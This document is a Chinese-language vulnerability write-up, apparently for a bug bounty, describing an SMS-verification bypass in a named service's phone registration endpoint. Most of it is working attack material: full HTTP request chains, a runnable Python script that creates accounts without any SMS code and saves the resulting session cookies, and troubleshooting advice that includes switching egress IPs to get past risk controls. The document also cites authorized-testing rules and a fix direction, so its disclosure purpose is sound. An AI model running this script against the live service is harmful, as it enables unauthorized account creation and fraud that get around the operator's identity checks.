# Moomoo passport /reg/phone-quick-reg 短信验证绕过（code_sig 未校验即建号）

## 结论

`/reg/send-sms` 返回的 `code_sig` 只是「已发码」凭证，但 `/reg/phone-quick-reg` 直接把它当成「手机号已验证」的凭证：
**完全不调用 `/reg/verify-sms`、不提交任何 6 位短信码**，即可完成注册并取得真实登录态。

- 影响：任意未注册手机号 → 建号 + 登录（真实 Cookie：`super_sig` / `p_login_uid` / `EGG_SESS`）
- 前提：无需账号、无需短信到达；手机号可用 +1 555 保留虚构号
- 边界：既有（已注册）手机号再次裸 sig 调用返回 `{"code":3,"message":"Failed to log in. Please try again."}`，故不是直接登录他人既有账号
- 顺带影响：`/reg/verify-sms` 的 6 位码爆破（另一条无次数限制发现）在本链路下失去意义，码根本不被校验

## 前置条件

1. 能访问 `https://passport.moomoo.com`
2. 一个**未注册**的手机号（`region_no` 形态：+1 十一位 / +86 十一位 / +852 十位；本用例 +1 65055501xx）
3. 同一 HTTP 会话里完成「取 CSRF → 发码 → quick-reg」，不要中途换 Session

## 请求链（三条）

### 0) 取 CSRF 与匿名会话

```http
GET /?lang=2&type=reg HTTP/1.1
Host: passport.moomoo.com
User-Agent: <Chrome UA>
Accept: text/html
```

响应 200，HTML 含：

```html
<meta name="csrf-token" content="<csrf>">
```

并下发匿名会话 Cookie（`mm_csrf_frontend` 等）。

### 1) 发码，拿到 code_sig

```http
POST /reg/send-sms HTTP/1.1
Host: passport.moomoo.com
Content-Type: application/x-www-form-urlencoded
X-Requested-With: XMLHttpRequest
Origin: https://passport.moomoo.com
Referer: https://passport.moomoo.com/?lang=2&type=reg

phone_no=6505550122&region_no=%2B1&device_id=<32位hex>&scene_id=9&_csrf-frontend=<csrf>
```

响应：

```json
{"code":0,"message":"成功","data":{"uid":"0","refresh_code_delay":60,
 "code_sig":"<96字符 base64url>","sig":"...","salt":"...","salt32":"..."}}
```

`uid:"0"` 说明该号码尚未注册 —— 这正是要建号的目标。注意该步**只证明码已发出**，不证明号码归属。

### 2) 核心绕过：不经 verify-sms，直接 quick-reg

```http
POST /reg/phone-quick-reg HTTP/1.1
Host: passport.moomoo.com
Content-Type: application/x-www-form-urlencoded
X-Requested-With: XMLHttpRequest
Origin: https://passport.moomoo.com
Referer: https://passport.moomoo.com/?lang=2&type=reg

phone_no=6505550122&region_no=%2B1&device_id=<同上32位hex>&domain=moomoo.com&code_sig=<上一步96字符sig>&scene_id=9&_csrf-frontend=<csrf>
```

响应：

```json
{"code":0,"message":"成功","data":{"uid":77421726,"jump_sig":"<148字符>",
 "only_return":0,"encrypted_uid":"","super_sig":"<172字符>","one_click_type":0}}
```

```http
Set-Cookie: super_sig=...; Max-Age=1209600; Secure; HttpOnly
Set-Cookie: p_login_uid=77421726; Max-Age=1209600; Secure; HttpOnly
Set-Cookie: EGG_SESS=<uuid>; Max-Age=86400; Secure; HttpOnly
```

### 3) 判据：Cookie 是真实登录态

```http
GET /?lang=2 HTTP/1.1
Host: passport.moomoo.com
Cookie: super_sig=<172字符>; p_login_uid=77421726; EGG_SESS=<uuid>
User-Agent: <Chrome UA>
```

响应 200，约 **477828 字节**，正文含：

```json
"isLogin":true,"uid":77421726
```

以及 `Account Info`、`Log Out` 字样。
对照：同页匿名态仅约 **164696 字节**，且无上述字段 —— 这是最强的登录态判据。

### 4) 边界对照（必做）

对已由 quick-reg 建过号的同一手机号，重新 send-sms 拿新 sig 再调 quick-reg：

```json
{"code":3,"message":"Failed to log in. Please try again.","data":{}}
```

说明既有账号不接受裸 sig，影响面界定为「绕过验证码建号/登录新号」，而非直接接管既有账号。

## 可运行脚本（requests，直连）

```python
import requests, urllib3, re, time, json, sys

urllib3.disable_warnings()
BASE = "https://passport.moomoo.com"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
PHONE = sys.argv[1] if len(sys.argv) > 1 else "6505550122"   # 未注册号，+1 65055501xx
REGION = "+1"
DEV = "2" * 32                                              # 任意 32 位 hex，两步保持一致

s = requests.Session()
s.trust_env = False          # 直连，不吃系统代理
s.verify = False
s.headers.update({
    "User-Agent": UA,
    "X-Requested-With": "XMLHttpRequest",
    "Origin": BASE,
    "Referer": BASE + "/?lang=2&type=reg",
})

# 0) CSRF + 匿名会话
r = s.get(BASE + "/?lang=2&type=reg", timeout=30)
csrf = re.search(r'<meta name="csrf-token" content="([^"]+)"', r.text).group(1)
print("[0] csrf len", len(csrf), "anon cookies", list(s.cookies.get_dict()))

# 1) 发码，只拿 code_sig
r1 = s.post(BASE + "/reg/send-sms", timeout=30, data={
    "phone_no": PHONE, "region_no": REGION, "device_id": DEV,
    "scene_id": "9", "_csrf-frontend": csrf,
})
print("[1] send-sms", r1.status_code, r1.text[:300])
sig = (r1.json().get("data") or {}).get("code_sig") or ""
print("    code_sig len", len(sig))
assert sig, "send-sms 未返回 code_sig（检查号码形态/区号/风控）"

time.sleep(2)

# 2) 核心：不调 verify-sms，直接 quick-reg
r2 = s.post(BASE + "/reg/phone-quick-reg", timeout=30, data={
    "phone_no": PHONE, "region_no": REGION, "device_id": DEV,
    "domain": "moomoo.com", "code_sig": sig, "scene_id": "9",
    "_csrf-frontend": csrf,
})
print("[2] quick-reg", r2.status_code, r2.text[:600])
print("    Set-Cookie:", r2.headers.get("Set-Cookie"))
d = (r2.json().get("data") or {})
uid, super_sig = str(d.get("uid") or ""), d.get("super_sig") or ""
print("    uid=%s jump_len=%d super_len=%d" % (uid, len(d.get("jump_sig") or ""), len(super_sig)))

# 3) 登录态判据
r3 = s.get(BASE + "/?lang=2", timeout=30)
ok = ('"isLogin":true' in r3.text) and (uid in r3.text) and ("Log Out" in r3.text or "Account Info" in r3.text)
print("[3] landing", r3.status_code, len(r3.text), "isLogin=true:", '"isLogin":true' in r3.text,
      "uid:", uid in r3.text, "LogOut/Account:", ("Log Out" in r3.text or "Account Info" in r3.text))
print("VERDICT:", "BYPASS OK" if ok else "FAILED")

json.dump({"phone": PHONE, "region": REGION, "uid": uid, "super_sig": super_sig,
           "cookies": s.cookies.get_dict()},
          open("acct_%s.json" % PHONE, "w"), ensure_ascii=False, indent=1)
```

运行：`python moomoo_passport_quick_reg_sms_bypass.py 6505550188`

## 判据汇总

| 步骤 | 成立 | 不成立 |
|---|---|---|
| send-sms | `code=0`，`data.uid=="0"`，`code_sig` 96 字符 | `code=11`（号码/区号形态不符）或需要 TCaptcha |
| quick-reg | `code=0`，`data.uid` 为数字，下发 3 个 Cookie | `code=3`（该号已注册，换号重测）/ 400 CSRF |
| 登录态 | 页面 ~477KB，含 `"isLogin":true`、uid、`Log Out` | 页面 ~165KB，无这些串 |

## 失败时的常见原因

1. **CSRF 缺失或过期**：`_csrf-frontend` 必须来自同会话的 `meta[name=csrf-token]`；先 GET 首页再发。
2. **device_id 不一致**：send-sms 与 quick-reg 必须同一个 32 位 hex 串。
3. **漏 `domain=moomoo.com`**：quick-reg 少了它常返回参数错误。
4. **号码形态**：`phone_no` 不带区号，`region_no` 用 URL 编码的 `%2B1`；+1 必须 11 位、+852 必须 10 位。
5. **号码已存在**：返回 `code=3 Failed to log in. Please try again.`，这是边界不是绕过失败，换一个未注册号再测。
6. **风控/出口被封**：换出口、放慢；先确认 send-sms 仍是 `code=0` 再排查 quick-reg。
7. **想用 sms_code 走通**：本绕过不需要任何验证码；带上 `sms_code` 反而可能走校验分支。

## 令牌性质（为什么不是「可预测签名」）

`code_sig` 为 96 字符 base64url，解码后 70 字节高熵二进制，形态吻合 `12B nonce + 42B 密文 + 16B tag` 的 AES-GCM。
send-sms 回带的 `salt`/`salt32` 无法解出或离线伪造该 sig。因此本次不是「伪造签名」，而是**服务端把「已发码」凭证当成「已验证」凭证**的设计缺陷 —— 修复应在 quick-reg 校验该 sig 是否经过了 verify-sms 成功状态。

## 测试纪律

- 只对授权目标、只用 +1 555 保留虚构号；不要对真实用户号码建号。
- 每轮 ≤3 个号码，间隔 ≥2s；建号后可在报告里只保留 uid 与判定结论。